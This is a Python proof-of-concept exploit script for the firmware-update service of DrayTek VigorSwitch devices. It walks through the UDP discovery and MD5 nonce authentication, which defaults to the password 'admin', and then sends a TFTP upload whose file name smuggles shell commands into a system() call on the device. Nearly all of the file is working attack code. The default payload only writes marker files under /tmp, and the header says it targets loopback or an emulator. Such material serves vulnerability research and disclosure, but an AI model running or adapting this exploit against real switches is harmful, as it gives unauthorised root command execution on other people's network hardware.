#!/usr/bin/env python3
"""PoC client for the DrayTek VigorSwitch MFUU (dray_fwup) service.

Protocol (reverse-engineered from /sqfs/bin/oneTimeCall, mfuu_main @0x4104c4):
  1. UDP <host>:56415  discovery   -> server replies with IP/mask/MAC, a 24-char nonce and the model string
  2. UDP <host>:56415  auth        -> MD5("root:Vigor:" + <admin password> + <nonce>) hex, plus the device MAC
  3. UDP <host>:69     TFTP WRQ    -> file name taken verbatim from the request
  4. UDP <host>:69     TFTP DATA 1  -> a short block (<512 bytes) ends the upload; the server then runs
                                       system("/bin/firmware_upgrade <file name>")  (mfuu_main @0x410d1c-0x410d50)

Only loopback / an emulated device is contacted.  Standard library only.
"""
import argparse, hashlib, socket, sys, time

CTRL_PORT, TFTP_PORT = 56415, 69

def recv(sock, n=4096, timeout=5.0):
    sock.settimeout(timeout)
    try:
        return sock.recv(n)
    except socket.timeout:
        return None

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--password", default="admin")
    ap.add_argument("--filename", default="poc.all;id > /tmp/mfuu_id;touch /tmp/mfuu_pwned")
    ap.add_argument("--payload", default="MFUU-POC-PAYLOAD")
    ap.add_argument("--tftp-port", type=int, default=TFTP_PORT)
    ap.add_argument("--stage", choices=["discover", "auth", "upload"], default="upload")
    a = ap.parse_args()
    c = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    c.bind(("0.0.0.0", 0))
    dst = (a.host, CTRL_PORT)

    # 1. discovery: opcode 0x80 at byte 1, magic "DRAYTEK" at offset 4
    c.sendto(b"\x00\x80\x00\x00DRAYTEK" + b"\x00" * 32, dst)
    r = recv(c)
    if not r or len(r) < 0x42 or r[1] != 0x80:
        print("[-] no discovery reply: %r" % r); return 2
    ip, mask, mac, nonce, model = r[4:8], r[8:12], r[12:18], r[0x2a:0x42], r[0x42:].split(b"\0")[0]
    print("[+] discovery reply (%d bytes): ip=%s mask=%s mac=%s" % (len(r), ".".join(map(str, ip)), ".".join(map(str, mask)), ":".join("%02x" % b for b in mac)))
    print("[+] nonce=%s model=%r" % (nonce.decode("latin1"), model.decode("latin1")))
    if a.stage == "discover":
        return 0

    # 2. auth: opcode 0x82 at byte 1, MAC at 0x0c, MD5 hex at 0x12
    digest = hashlib.md5(b"root:Vigor:" + a.password.encode() + nonce).hexdigest().encode()
    c.sendto(b"\x00\x82\x00\x00" + b"\x00" * 8 + mac + digest, dst)
    r = recv(c, timeout=5.0)
    if not r or len(r) < 5 or r[1] != 0x82 or r[2:5] != b"\x00\x05\x01":
        print("[-] auth rejected (password %r): %r" % (a.password, r)); return 3
    print("[+] auth accepted with password %r, reply=%s" % (a.password, r[:5].hex(" ")))
    if a.stage == "auth":
        return 0
    time.sleep(0.3)

    # 3. TFTP WRQ with the crafted file name
    t = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    t.bind(("0.0.0.0", 0))
    tdst = (a.host, a.tftp_port)
    wrq = b"\x00\x02" + a.filename.encode() + b"\x00octet\x00"
    t.sendto(wrq, tdst)
    r = recv(t)
    print("[+] WRQ %r -> %s" % (a.filename, r.hex(" ") if r else "no reply"))
    if not r or r[:4] != b"\x00\x04\x00\x00":
        print("[-] no ACK(0)"); return 4

    # 4. one short DATA block ends the upload
    data = b"\x00\x03\x00\x01" + a.payload.encode()
    t.sendto(data, tdst)
    r = recv(t)
    print("[+] DATA block 1 (%d bytes) -> %s" % (len(a.payload), r.hex(" ") if r else "no reply"))
    if not r or r[:4] != b"\x00\x04\x00\x01":
        print("[-] no ACK(1)"); return 5
    print("[+] upload finished; the device now executes: /bin/firmware_upgrade %s" % a.filename)
    return 0

if __name__ == "__main__":
    sys.exit(main())
